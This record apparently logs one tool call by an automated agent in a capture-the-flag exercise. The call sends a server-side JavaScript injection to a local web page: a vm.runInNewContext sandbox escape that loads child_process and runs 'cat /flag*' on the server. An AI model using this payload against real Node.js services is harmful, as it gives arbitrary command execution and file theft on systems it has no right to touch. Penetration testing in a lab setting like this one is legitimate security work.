# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success if response contains flag or differs from baseline TypeError","directly_call_identifier":"ssjs_vm_escape_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"content-type\": \"application/x-www-form-urlencoded\", \"https\": \"auto\", \"keyword\": \"flag\", \"method\": \"POST\", \"post-params\": \"solution=vm.runInNewContext('process.mainModule.require(\\\\'child_process\\\\').execSync(\\\\'cat /flag*\\\\').toString()', {process: process})\", \"redirect-times\": 3, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32824/page\"}","next_movements":[{"id":"ssjs_vm_escape_test","op":"doing"}]}
```

